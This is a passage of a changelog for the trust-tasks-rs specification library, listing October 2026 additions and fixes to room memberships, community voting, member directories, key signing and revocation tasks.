  Item 3: unsupportedSecrecy names a level the community does not serve; a community serving sealed or talliedEncrypted refuses a manifest that breaks the trustee rules with invalidManifest.



## [0.32.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.32.5...trust-tasks-rs-v0.32.6) — 2026-10-20


### Added

- **vtc/rooms/offers**: List 0.3 — renewals of the admissions a member holds; rooms/keys/act 0.6 completes it; groups bindings refuse an unserved kind ([#843](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/843))

A group's room binding says the community renews each admission it made "while
  the member stays in the group". Nothing defined how an already-admitted member
  receives renewed credentials. `offers/list` carries only an offer's three
  credentials, and `memberships/list` carries none by design. So an admission
  could only be carried past its `validUntil` by an administrator removing and
  re-admitting the member.

  - vtc/rooms/offers/list/0.3: the response gains `renewals`. For an admission the
    caller holds, it lists the room's fresh membership and authority credentials,
    granting the same actions until a later `validUntil`. `renews` names the
    expiry of the ones they replace. There is no invitation: a renewal is never a
    second way in.
    The community issues a renewal through the room's key holder before
    recording it, and lists only the latest one per admission. A renewal stays
    listed on the first page until what it renews expires, the member is removed,
    or a later renewal supersedes it. The community records the renewed
    `validUntil` as the admission's own.
    A surface stores a renewal in place of the credentials it renews, never
    beside them, and treats storing it twice as success. It never accepts a
    renewal.
  - vtc/_shared/0.1/community-room: `Renewal` and `RenewalCredentials`, additive.
  - rooms/keys/act/0.6: the table adds vtc/rooms/offers/list/0.3, in the offer
    types' row and on their terms. 0.5's table is closed, so a 0.5 key holder
    refuses 0.3 with `typeNotActable`.
  - vtc/groups/bindings/add/0.1: item 6 renews a room binding's admissions
    through offers/list 0.3. New code `kindNotServed` (item 7): a community that
    serves room bindings only may refuse a grants or role binding after item 1,
    and never records a binding it does not provision.
  - vtc/rooms/memberships/list/0.1: a row for an admitted room with a renewal
    listed, which the surface stores before anything else it offers.
  - RoomBindingSpec's description points at the renewal path.



## [0.32.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.32.4...trust-tasks-rs-v0.32.5) — 2026-10-20


### Added

- **vta/pcs/voter**: The engine signs the voter's requests to the community as the member — register's ticketDocument, and voter/read ([#841](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/841))

* spec(vta/pcs/voter/register): the engine signs the ticket request as the member (optional `member`, `ticketDocument`)

  A voter's membership DID usually lives in their VTA, so a client could not sign vtc/elections/tickets/issue as the member without a general signing oracle. The request may now name `member`; the engine then also returns `ticketDocument`, the tickets/issue request already signed as that DID for `authentication`, with exactly this response's payload, to send unchanged. The engine signs only that document type with only that payload — `member` confers no other signature — under pcsVoter and standing to act as the member, as vta/pcs/vote signs the cast.

  On a repeat the engine returns the document it kept for that member, unchanged, so the community answers a resend with its first answer rather than as a second request. New code `memberNotHeld`, checked before anything is allocated. Additive: both members optional; trust-tasks-rs semver-checks report no update required.



## [0.32.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.32.3...trust-tasks-rs-v0.32.4) — 2026-10-19


### Fixed

- **device**: Register pcs-voter in device/_shared 0.1 too — appended, as the 0.2 pcsVoter is ([#836](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/836))

device/list/0.1 and device/register/0.1 reference device/_shared/0.1, whose Capability enum (kebab-case) is the one a VTA publishing device/list 0.1 checks a capability against. #834 registered the voter capability in 0.2 only, so a VTA listed pcs-voter under ext as unregistered. Appended at the end: cargo semver-checks against 0.32.3 reports no semver update required.



## [0.32.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.32.2...trust-tasks-rs-v0.32.3) — 2026-10-19


### Added

- **voting**: Community voting — voting/* (the ballot box), vtc/elections/* (the registrar) and vta/pcs/voter/* + vta/pcs/vote (the voter's agent) ([#834](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/834))

* feat(voting): community voting — voting/* (the ballot box), vtc/elections/* (the registrar) and vta/pcs/voter/* + vta/pcs/vote (the voter's agent)

  Twenty-one draft 0.1 tasks for VTI-VOT-001 – 100 (dtgwg-vti-spec, Community
  Voting chapter). A member proves only that they may vote, never who they are,
  and anyone permitted to read the board can recount it.

  - voting/_shared/0.1: CONVENTIONS.md (separation of registrar and ballot box,
    the exact cryptographic binding — deployment label, ticket class
    voter/<electionId>, hash-to-G1 election point, framed ballot context, cast,
    admission, RFC 9162 board hashing — authorization, VTA custody, privacy,
    shared error local parts, retry safety) and voting.schema.json (Manifest,
    Question, Ballot, Cast, BoardHead, BoardEntry, MerklePath, ElectionResult,
    ElectionSummary, VotingParameters, Disclosure …).
  - voting/*: election/{register,show,close,cancel}, ballot/cast (HTTPS binding
    always accepted, one-time did:key issuer, signed receipt, idempotent),
    board/{head,read,inclusion,consistency}, result/show. 0.1 serves open
    elections only; sealed and tallied-encrypted await the trustee tasks.
  - vtc/elections/*: create (binding elections park for a second
    administrator), list, show (disclosure, kept checkpoints, certified result),
    close, cancel, certify (the VTC verifies the board itself), tickets/issue
    (blind, one per eligible party, recorded before answering).
  - vta/pcs/voter/{register,accept,receipt} and vta/pcs/vote: a voter key per
    election, the blinded ticket request, the signed cast document the client
    sends itself, receipt keeping and inclusion checking. New capability
    `pcsVoter` in device/_shared/0.2 Capability.

  Bindings regenerated (Rust, TypeScript, Go, Dart); check-bindings agrees and
  the Rust conformance suite passes. Reference implementation of the binding:
  vti-voting in verifiable-trust-infrastructure.

- **vtc/groups**: Appointing group managers — vtc/groups/managers/{add,remove}/0.1; create refuses an unserved dynamic group ([#833](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/833))

* feat(vtc/groups): appointing group managers — vtc/groups/managers/{add,remove}/0.1; create refuses an unserved dynamic group

  The groups family made a manager an access-control resource grant,
  `vtc.groups.manage` qualified `group:<groupId>`, "never this record". But no
  task wrote that grant. The general `acl/grant` caps a grant by the holder's
  role ceiling, so only an administrator could ever manage a group.

  - vtc/groups/managers/add/0.1: a manager of the group, or a holder of the
    unqualified capability, appoints an active member. The appointment is a
    resource grant on the appointee's entry, delegated by the signer, which sits
    beside the role and never inside its ceiling, so a member with no
    administrative role may hold it. The signer must cover the grant. It is
    reviewed like any delegated grant when its granter departs, and withdrawn
    with the group or the holder's departure. The group's record never decides
    who manages it. Codes: notFound, entryNotFound, alreadyManager.
  - vtc/groups/managers/remove/0.1: a manager steps down, or a holder of the
    unqualified capability removes another manager's appointment. Managers of
    one group do not remove one another. Codes: notFound, notManager.
  - vtc/groups/create: `kindNotServed` lets a community that serves only static
    groups refuse a dynamic one after checking its rule. It never stores a
    dynamic group it does not compute.
  - group.schema.json: `managers` points at the new task.



### Fixed

- **device**: PcsVoter is appended to Capability, not inserted — no existing variant moves ([#835](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/835))
- **vtc/directory/card/present**: A Data Integrity presentation binds through its signed nonce and domain ([#831](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/831))

Producer conformance required a Data Integrity presentation's proof to carry `challenge` equal to the document's `id` and `domain` equal to the community's DID. Neither member is signed by the Data Integrity libraries the implementations use: a proof stating them either fails to verify or carries them unsigned, where they bind nothing. The presentations this ecosystem already produces for a verifier (`vta_sdk::vp::build_di_vp`, the OpenID4VP DI path, the personhood assertion) put `nonce` and `domain` on the presentation itself, which the holder's proof covers.

  The binding is now the presentation's own `nonce` (this document's `id`) and `domain` (the community's DID), signed by the holder proof; a proof that also states `challenge` or `domain` must state the same values. The consumer's item 3 is unchanged: it verifies "the binding above".

  No schema change beyond the presentation's description; the generated libraries carry the new text in their documentation.



## [0.32.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.32.1...trust-tasks-rs-v0.32.2) — 2026-10-19


### Fixed

- **vtc/directory/images/upload**: TooLarge also refuses a picture beyond the decoding bound ([#829](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/829))

images/upload declared `tooLarge` for `data` that decodes to more than 262144 bytes, and item 2 refuses it before decoding. But the payload schema already bounds `data` to exactly 262144 bytes, so a conforming community could never send the code. The schema answers malformedRequest first.

  The bound that matters is the other one. A PNG of a few kilobytes can claim tens of thousands of pixels across, which is a decompression bomb, and nothing in the specification told a community to stop it. Item 2 now requires a community to bound what it decodes, the pixels a picture may claim and the memory its decoding may take, and to refuse a picture beyond either with `tooLarge`. The code's meaning says the same.

  No schema change; the generated Rust carries the new meaning in its documentation.

- **vtc/directory/card/publish**: The card names its signer as issuer, so an agent-held key can sign it ([#830](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/830))

card/publish allowed a card no members but `@type`, `version`, `uid`, `kind`, `updated` and `proof` besides its values. That left a member whose key their agent holds, the usual case, with no way to sign it: keys/sign-document signs a document only as the DID it names in `issuer` or `controller`, and the card could name neither.

  The card now carries `issuer`, the membership DID, as a required member that carries no directory value. Item 4 checks it is the member's DID. The mapping section says why it is there, and a card/public reader checks it names the DID that signed. It adds no identifier: the proof's verificationMethod already names the DID, and the recognition record the card hangs from names it too. The correlation paragraph is corrected to say so.

  The examples gain `issuer`, and their cardDigest is recomputed (zQmcjRKZd1TExLaEuMVv5xe2tTx4a1YkRQ58zwVrnByxYS4). The PublishedCard description in the shared schema lists `issuer` among the members a consumer checks; the bindings are regenerated for that description.



## [0.32.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.32.0...trust-tasks-rs-v0.32.1) — 2026-10-19


### Added

- **vtc/directory**: Pictures and external cards — images/upload, images/get, card/publish, card/public ([#826](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/826))

The two parts of the member directory that had no Trust Task.

- **vtc/directory**: Disclosure — the statement of what a community's directory discloses, and to whom; join manifest 0.4 carries it ([#823](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/823))

A community offering a member directory must publish a statement of what it discloses and to whom, generated from its configuration, and show it to applicants before they apply (VTI-DIR-130). No task carried one.

  vtc/directory/disclosure/0.1 returns it. The request carries nothing; any reader the community answers vtc/join-requests/manifest for may read it, with or without a proof. The statement (`DirectoryDisclosure`, in directory/_shared/0.1/disclosure-statement.schema.json) lists every active field with its source, ceiling, default visibility and whether it is searchable or a facet; what a new card gets (listing, search, and introductions where the community delivers them); how far a member's membership DID can reach; whether administrators keep notes; whether the community has groups, and how long their membership credentials last; and whether a card can be published beyond the community. Every audience is an upper bound, since policy only narrows. It names itself with a statementDigest (JCS without the digest, SHA-256 multihash), so an applicant can record which statement it was shown. It carries no timestamp, so the digest changes exactly when what it says changes.

  vtc/join-requests/manifest/0.4 adds one optional response member, directoryDisclosure: the same statement, present exactly where the community offers a directory, outside every criterion, so no requirementsDigest moves. Nothing else changes from 0.3.



### Specifications

- **rooms/owner/group**: Add 0.3 and renew 0.2 settle a pending removal by remove 0.3 item 8 ([#824](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/824))

rooms/owner/group/remove 0.3 item 8 settles a pending removal "at a later
  request — of this task or of any other that settles the room's pending
  advance", and has that other task refuse with its own hostRefused carrying
  {member, code, listKept}. add and renew are those other tasks, and neither
  said so: their item 6 knew only the epoch check (read alone, it never
  redelivers the removal's revocation list), and their hostRefused meant "the
  host declined the epoch advance; nothing was changed" with no details shape.
  OpenVTC/verifiable-trust-infrastructure #2191 implements remove 0.3 item 8
  before add and renew at every version, so that implementation diverged from
  the add and renew specifications it serves.

  rooms/owner/group/add 0.3 and rooms/owner/group/renew 0.2:
  - item 6.1 settles a pending removal by remove 0.3 item 8, in full and before
    the request's own work; item 6.2 is the old epoch check for every other
    pending advance (and now says an unanswered rooms/info is hostUnreachable);
  - add earlierRemovalRefused {member, code, listKept}, the same code and
    details remove 0.3 uses, so all three tasks report it alike;
  - hostUnreachable gains details.stage (revocation | advance) as remove 0.3;
    hostRefused gains a bounded details {code, reason} and means only that the
    host declined this request's own advance.
  Payload and response schemas unchanged.

  Earlier versions (add 0.1/0.2, renew 0.1) are untouched. The new versions'
  compatibility notes say what a recipient answers there, which is what remove
  0.3 item 8 already requires: hostRefused carrying {member, code, listKept}
  (their hostRefused declares no details shape) and hostUnreachable with no
  details.

  remove 0.3 item 8 is edited in place, errata-style: its "at another task"
  clauses now name add 0.3 / renew 0.2's earlierRemovalRefused and stage, and
  keep hostRefused for versions declaring no such code. No pre-existing
  version's wire behaviour changes.



## [0.32.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.31.16...trust-tasks-rs-v0.32.0) — 2026-10-18


### Added

- **vtc/directory**: The member directory — fields, cards, entries, introductions, admin notes, export — and community groups ([#817](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/817))

Rebuilt on main after #815, #819, #820 and #821. Groups: dynamic-group opt-out, issuance through keys/sign-document, the vtc-group template shape, a 30-day credential default. card/update admits a key delegated under auth/oob/grant/0.2, except for widening to public or turning on external listing. Shared defs named FieldVisibility, CardBlobRef and GroupJoinRequest so they do not collide with the rooms family's Visibility and BlobRef or the existing JoinRequest in generated bindings.

- **auth/oob**: A sign-in grant may delegate signing of named task families to the starter key for the session ([#820](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/820))

prove/0.2, grant/0.2 and respond/0.2. Step 2 may offer a `signingScope`
  (task families as slug prefixes); the grant copies it, so the member's
  assertionMethod signature over the grant is the delegation: the starter
  key K_b may sign documents of those families as the member, for the
  session redeem creates, and no longer. The service checks the scope at
  respond against what step 2 offered.

  grant/0.2 states what a delegated key may never sign, whatever the
  scope: anything needing an assertionMethod proof or a gesture; anything
  that confers or withdraws authority (role, capability, ACL entry,
  membership, credential, key, delegation, session — asking for a
  credential the member's own agent accepts as an offer, or ending its
  renewal, is not that, so plain group join/leave is allowed); a consent or a
  publication beyond the service's members; or an identifier asserted in
  the member's name to another party. Authority is the member's standing
  read at execution time, on the session's own surface only.

  Motivated by the VTC member directory ([#817](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/817)): the member portal signs
  vtc/directory and vtc/groups documents with its sign-in key.

- **keys**: Sign-document — a Data Integrity proof from a held key, as the DID the document names ([#819](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/819))

A VTC issues DTG credentials as its community DID and as each group's
  DID, but the keys behind those DIDs are held by its VTA and never leave
  it. keys/sign cannot produce a Data Integrity proof at a custodian that
  frames its general oracle, and keys/derive-and-sign-document signs as a
  derived path, not as a DID with a key record.

  keys/sign-document/0.1 is a narrow sibling of sign-jws and sign-csr:

  - The producer names a key and sends a document without a proof; the
    custodian canonicalises it (RFC 8785), writes the proof configuration
    (cryptosuite, verificationMethod, created) and signs only the
    eddsa-jcs-2022 hash data. No caller-supplied signing input.
  - Issuer binding: the document's issuer (or issuer.id) and/or controller
    must name a DID the key is a verification method of, compared
    verbatim, and that DID's document must list the key under the
    requested proofPurpose (assertionMethod or authentication only). A
    document naming neither is refused, as is one already carrying a
    proof (never stripped, never extended into a set).
  - Ed25519 / eddsa-jcs-2022 only: the P-256 keys custodians hold are
    bound to foreign protocols that fix the curve, and none is an
    issuer's.
  - Gated on its own signDocument capability (sign-document in 0.1),
    registered in device/_shared; sign is neither required nor accepted.
  - An unknown key and one outside the producer's scope are the same
    keys:notFound.

  Bindings regenerated (Rust, TS, Go, Dart); no version bumps.

- **persona/contact**: Stars, petnames, lists and directory links kept only by the holder's agent; admin events 0.3 add directory and groups ([#815](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/815))

A member directory needs the four things a member keeps about others — a
  star, a private nickname, a personal list, a link to a directory entry — and
  none of them may live at the community: a VTC that stored them would hold the
  graph of who watches whom. They go in the member's own agent, beside the
  contact they are about.

  - persona/_shared/0.1/contact-annotations (new): Petname (<= 64, one line),
    ListId, ListIds, ListName, ListColour, ListOrder, DirectoryEntryId (opaque,
    pattern + maxLength only) and DirectoryRef {vtcDid, entryId}, ContactList.
  - persona/contact/put 1.1: starred, petname, lists, directoryRef (+ notes)
    as contact-level annotations, never part of a revision. A second,
    annotating form (contactId, no document) changes them without appending a
    revision; each given replaces, removeX removes, absent is unchanged. New
    codes notFound and listUnknown.
  - persona/contact/get 1.1: returns the contact's current annotations with any
    revision; `starred` always present.
  - persona/contact/list 1.1: annotations on every summary (not notes);
    filters starred, listId and directoryVtcDid; listUnknown.
  - persona/contact/lists/{list,show,put,delete} 1.0 (new): the holder's
    lists, context-scoped. Membership is set on the contact, so it has one
    writer; delete takes every contact off the list and deletes no contact.
  - Every one says the annotations never leave the holder's agent, and that
    being on a list, starred or given a petname must not be inferable by the
    person annotated or by any community — including through what the
    holder's client reads from a directory.
  - vtc/admin/events/{subscribe,event} 0.3 + _shared/0.3: topics `directory`
    (holders of vtc.directory.admin or vtc.directory.notes) and `groups`
    (holders of vtc.groups.manage, per qualified group). Hints only: no
    record, record id or DID in any member, ext included. Otherwise 0.2.

  1.0 and 0.2 are unchanged. Design: VTI docs/05-design-notes/vtc-member-directory.md
  §6, §7.3, §10.2, §11.3.



### Specifications

- **rooms/owner**: Register 0.2 reports the room's revocation list; group/remove 0.3 settles a refused redelivery ([#821](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/821))

Two gaps found implementing room revocation ([#804](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/804)) in OpenVTC/verifiable-trust-infrastructure.

  rooms/owner/register 0.2. rooms/owner/revoke requires a key holder to deliver
  the room's revocation list to a host before answering a registration, and
  register 0.1 declared no outcome for "registered, but the list did not reach
  the host". 0.2 answers success (the registration took effect) and adds a
  `revocation` response member: the list's head and `status` inForce / pending /
  refused (+ the host's `code`). hostUnreachable / hostRefused now report the
  registration only. The recipient SHOULD keep delivering a pending list on its
  own and MUST NOT repeat a refused one; a caller MUST treat anything but
  inForce as a room served without its withdrawals, MAY redeliver with
  rooms/owner/revoke (no withdraw), and MUST NOT re-register to repair it.
  Retention moves to durable for the outstanding delivery only. A 0.1 request in
  that state SHOULD still be refused with a message saying the room is
  registered — the least harmful answer 0.1 can give.

  rooms/owner/group/remove 0.3. 0.2 item 8 redelivers a pending removal's list
  and did not say what to do when the host refuses the repeat. Discarding it as
  item 6 does is unsafe here: the first delivery's outcome is unknown, so a
  `stale` (host accepted a later list) or `permissionDenied` refusal may come
  from a host enforcing this very list, and dropping the list would make the
  key holder's next list fail notAppendOnly or collide at a sequence the host
  holds. Item 8 now: listInvalid / entryNotPermitted / sequenceConflict discard
  the whole removal (list only while still held), as item 6; stale with a later
  held list delivers that list and confirms through it; anything else discards
  the advance and keeps the list. Whatever is discarded, the settling request
  is refused with the new code earlierRemovalRefused {member, code, listKept}
  (at another task, its own hostRefused), so a removal reported pending never
  vanishes inside a later success. Schemas unchanged.

- **rooms**: A curated record keeps the version its body was sealed at ([#816](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/816))

Curation MUST assign a record a new version (rooms/records/curate/0.1),
  and every curation but a retraction keeps the body. But a sealed body is
  bound — by the AEAD's associated data and by its author's signature
  (SealedRecordBody, rule 3) — to the version it was sealed at, and nothing
  in a stored or served record remembered that version. So archiving,
  restoring or pinning a record on an `attributed` or `private` room left it
  opening for nobody: every reader opened it at the new version. Two halves
  of the rooms family were contradicting each other.

  - SealedRecord gains an optional `version`: the version the ciphertext was
    sealed at, where that is no longer the record's own. A host records it
    when it stores a body, never changes it while the body is kept, and MUST
    serve it whenever it differs from the record's version — absent
    otherwise, so no record changes shape until a curation needs it. It is
    inside `sealed`, so the data commitment covers it.
  - Readers open and verify at it, and MUST refuse a `sealed.version`
    greater than the record's own (a body cannot be sealed for a version the
    room had not reached). SealedRecordBody's rule (3) now checks the body
    against the location it was sealed at.
  - A record curated by a host predating the member opens at neither version.
    A reader MAY try earlier versions, newest first, never above the record's
    own: the AEAD makes a wrong guess fail rather than mislead, and the
    author's signed location makes the one that opens the one the author
    wrote, so recovery does not trust the host for the answer.
  - rooms/records/curate/0.1 states the rule from its side: a curation MUST
    NOT alter a kept record's sealed content.

  Edited in place, as #807 added `roomProfile` to SealedRecordBody: the rooms
  family and its shared component are `draft`, and the addition is optional.
  Libraries regenerated (Rust, TS, Go, Dart); one negative example added
  (sealed.version 0).



## [0.31.16](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.31.15...trust-tasks-rs-v0.31.16) — 2026-10-18


### Added

- **vtc/rooms/memberships**: List — every surface shows a member the same rooms, and finishes an acceptance any other began ([#813](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/813))

A member reaches their community from several surfaces (member portal via
  the wallet, a terminal client, a phone). Each could see only the offers
  open now or accepted within the repeat window, so a room taken up in one
  was missing from the others after it; and an acceptance one surface began
  could be finished by no other, because every other minted a different
  KeyPackage and was answered alreadyAccepted.

  - vtc/rooms/memberships/list 0.1 (new): the community's own record of the
    caller's admissions to rooms it owns — offered, admitted or removed — for
    as long as it keeps the record, with no credentials. repeatAcceptUntil
    says while the Welcome is kept. Defines how a surface combines it with
    rooms/keys/list (custody) so every surface derives the same state, and
    forbids a surface keeping its own record of acceptance.
  - rooms/keys/key-package 0.2: returns the outstanding KeyPackage for the
    same room, member and invitation (alreadyMinted: true, original
    expiresAt) instead of minting another; invitation and expiresAt
    required. Mint, accept and Welcome now each answer a repeat with their
    first answer.
  - rooms/keys/act 0.5: adds vtc/rooms/memberships/list/0.1 to the table
    beside the offer types (act 0.4, #810), on their terms, as "the
    community types"; widens the type pattern to vtc/rooms/memberships/;
    KeyPackages from key-package 0.1 or 0.2. A new version, not an edit to
    0.4: the closed table admits a type 0.4 refuses.
  - vtc/_shared/0.1/community-room: RoomMembership.
  - vtc/rooms/offers/list 0.2, offers/accept 0.1: informative cross-links.

  Bindings regenerated (Rust, TS, Go, Dart); additive modules only.



## [0.31.15](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.31.14...trust-tasks-rs-v0.31.15) — 2026-10-17


### Added

- **vtc/community/theme**: Show and update — a community's own stylesheet for its console and member portal ([#811](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/811))

* feat(vtc/community/theme): show and update — a community's own stylesheet for its console and member portal

  A community could set an accent colour and a logo (vtc/community/branding),
  and nothing else about how its pages look. Administrators want to restyle
  their console and member portal at run time, without the operator-only
  admin_ui directory mode.

  vtc/community/theme/update/0.1 (new, draft):
  - An administrator replaces one stylesheet; the empty string removes it.
    Proof and issuedAt REQUIRED; audited by digest, never by text.
  - `dryRun: true` checks and answers with what would be stored, storing
    nothing, so a client can preview a theme exactly as stored.
  - The theme profile (P1-P8): design tokens on :root (light/dark), plus a
    small set of cosmetic properties on ordinary elements — colours,
    gradients, bounded borders/radius, font family/weight. No url()/@import/
    @font-face (a theme loads nothing), no !important, no escapes or `<`, and
    nothing that can move, size, hide, overlay or add content.
    `outsideProfile` names the line, column and profile item broken.
  - maxDocumentBytes 48 KiB both ways, for a 32 KiB stylesheet.

  vtc/community/theme/show/0.1 (new, draft):
  - Proof OPTIONAL and answerable to an unidentified caller: sign-in pages
    draw the theme before the visitor holds any identity.
  - Client requirements: re-check the profile before applying; render every
    surface where a person decides, approves, consents, signs or is warned
    in structural isolation from the theme; mark that a custom theme is on.

  Why no second-administrator consent: the profile and the isolation
  together mean a theme cannot change what another administrator is asked
  to approve, so it stays an ordinary configuration write.

  Bindings regenerated (Rust, TS, Go, Dart).



### Specifications

- **rooms/keys**: Act 0.4 — a member lists their offers at vtc/rooms/offers/list 0.2, and sees what each room is for ([#810](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/810))

rooms/keys/act/0.3's closed table admits vtc/rooms/offers/list/0.1 but not
  vtc/rooms/offers/list/0.2 ([#805](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/805)), which shows each offered room's current
  label and description (never its tags). A key holder conforming to act 0.3
  refuses a 0.2 listing with typeNotActable, so a surface that reads offers
  through act — pnm, the browser wallet — cannot use 0.2, and a member never
  sees a room's description before accepting.

  act 0.4:
  - The table's offers/list row lists vtc/rooms/offers/list/0.1 and
    vtc/rooms/offers/list/0.2 on the same terms: no presentation inserted,
    issuer REQUIRED and the DID the offer is addressed to (Producer item 2),
    resolved without a room credential (Recipient item 2b, which now names
    list/0.2 too).
  - New "What changed from 0.3" note; a request example completing a
    list/0.2 as the member.
  - Schemas otherwise identical to 0.3 (the type pattern already admits
    vtc/rooms/offers/); no error code added. vtc/rooms/offers/accept has only
    0.1, so nothing changes for it.

  vtc/rooms/offers/list/0.2, in place: its "Signing as the member" paragraph
  pointed at act "0.3 or later", which does not list it; it now points at
  act 0.4. Prose only; its wire is unchanged (SPEC §5.2 editorial, as #797).



## [0.31.14](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.31.13...trust-tasks-rs-v0.31.14) — 2026-10-17


### Added

- **rooms/keys/profile**: A room's own profile — name and description sealed inside the room, readable only by its members ([#807](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/807))

A member holding keys to many rooms saw a DID per room: nothing a member
  could read said what a room was, and the community's label for a room it
  owns reached only administrators and members it was offered to.

  - rooms/_shared/0.1: RoomProfile (name required ≤128, description ≤1000,
    tags ≤8, one emoji, ext) and RoomProfileStatement — the profile as a
    SealedRecordBody's new `roomProfile` member, signed by its author, with
    the author's authority chain and issuedAt. One record per epoch at
    profile_key(E) = HKDF(storage_key(E), "openvtc/room/profile/v1" ||
    roomId || u64be(E)) — 22 chars, indistinguishable from a random key, so
    the host cannot tell which record names the room; fixed key
    `room-profile` on open rooms. Readers accept only a chain conferring
    curate or admin, valid at issuedAt, issuedAt within the host's
    updatedAt window, not revoked at or before issuedAt; newest accepted
    epoch wins; a retraction (curate-gated at the host) clears it.
    Revocation is not retroactive.
  - rooms/keys/profile/read 0.1 (new): the member's key holder derives the
    location, walks epochs down, fetches as the member, verifies, and
    answers found/absent/cleared with stale, searched and rejected.
  - rooms/keys/profile/write 0.1 (new): the key holder signs as the member,
    embeds the chain, pads, seals under the current epoch and puts; clear
    retracts. Carries the rule that a key holder advancing an epoch
    re-writes the profile under the new one (fromJoin members can read it).
  - vtc/rooms/community/create 0.3, update 0.2: the community's VTA writes
    label/description (never tags) as the room's profile; the community's
    own authority confers admin, write and curate; response `roomProfile`.
  - Editorial pointers in rooms/owner/group/{add 0.2, remove 0.2, renew
    0.1}; vtc/_shared RoomLabel/RoomDescription say where they now go.
  - Rust, TypeScript, Go and Dart bindings regenerated.

- **rooms/keys/label**: A member's own private name, description, notes and tags for a room they hold ([#806](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/806))

A member holding several rooms could tell them apart only by names other
  parties gave them — the room's own profile, a community's offer label — or
  by their DIDs. Nothing let a member keep their own name for a room, and a
  person holding one room as two personas could not even tell the two
  rooms/keys/list entries apart (implementations carried the member in ext).

  - rooms/keys/label 0.1 (new): set, change or remove the member's personal
    label for one room — label (one line, 128), description (1000), notes
    (4000), tags (1–16 × 32) — kept by their key holder, keyed by room AND
    member, never sent to the room, its host, its owner or a community, never
    logged. Patch semantics (each detail given replaces, absent unchanged,
    removeX removes one), idempotent (changed: false on a repeat), no
    precondition. notHeld answers both "no group state" and "not a member you
    act as". Delegates refused. Kept and backed up with the group state for
    that room and member, discarded with it, and not on removal from the room.
  - rooms/keys/list 0.2: each entry names its `member` (one entry per room
    and member, for the members the caller may act as); `includePersonal`
    (off by default) returns each entry's `personal` label. A consumer sends
    a label nowhere but to the member; a wallet does not hand one to a
    website unless the member chose to.
  - rooms/_shared/0.1/personal-label (new): PersonalLabel and its details.

  Informative display precedence: personal label, then the room's own
  profile name, then the community's offer label, then the DID.

- **vtc/rooms/community**: Update — administrators name, describe and tag the rooms the community owns ([#805](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/805))

A community could name a room it owns only once, at create, with no
  description, and nothing could change it afterwards — so neither its
  administrators nor the members it offers a room to could tell what each
  room was for.

  - vtc/rooms/community/update 0.1 (new): change a community-owned room's
    label, description (or removeDescription) and tags. vtc.rooms.manage;
    proof and issuedAt REQUIRED; reason audited with each changed detail's
    previous and new value; same values answer changed: false and write
    nothing; notFound for a room the community only hosts. Designed for
    no operation-bound step-up: it reaches no key holder and confers
    nothing.
  - vtc/rooms/community/create 0.2: optional description and tags.
  - vtc/rooms/community/get 0.2, list 0.2: CommunityRoomV2 — description,
    tags, detailsUpdatedAt/detailsUpdatedBy; list filters by tag.
  - vtc/rooms/offers/list 0.2: OfferV2 carries the room's current
    description (never its tags).
  - vtc/_shared/0.1/community-room: additive $defs RoomDescription,
    RoomTag, RoomTags, CommunityRoomV2, OfferV2 (the RecordMetadataV2
    pattern), so every 0.1 task keeps its published shape.

  Details stay the community's owner-side record: never in the host
  record, the room, or anything sent on its host path.

- **rooms**: Revocation — a removal takes effect at the host at once ([#804](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/804))

A room can now withdraw credentials it issued before they expire, and a
  host refuses them from the moment it accepts the withdrawal.

  - rooms/_shared/0.1: RevocationList (room-signed, cumulative, sequenced,
    append-only), RevocationEntry (credential | subject | room, keyed on
    validFrom vs revokedAt so a party can be re-admitted), RevocationHead.
    AuthorityPresentation states that every credential's proof must be made
    by a key of its own issuer, and that a host holding a list refuses any
    chain containing a revoked link, under every task and version.
  - rooms/revocations/put 0.1 (new): an admin delivers the list; the host
    enforces it immediately on every path.
  - rooms/revocations/get 0.1 (new): an admin reads the held list, to
    confirm enforcement or recover a lost list.
  - rooms/owner/revoke 0.1 (new): the owner's key holder signs the next
    list as the room and pushes it to every host — outbound only.
  - rooms/owner/group/remove 0.2: withdraws the member first, then
    advances the group; refuses a private room.
  - vtc/rooms/community/members/remove 0.2: open and attributed rooms
    withdraw the member's credentials (and an open offer's) at the host.
  - Editorial pointers in group/remove 0.1, owner/claim 0.1 and
    vtc/rooms/community/members/remove 0.1.



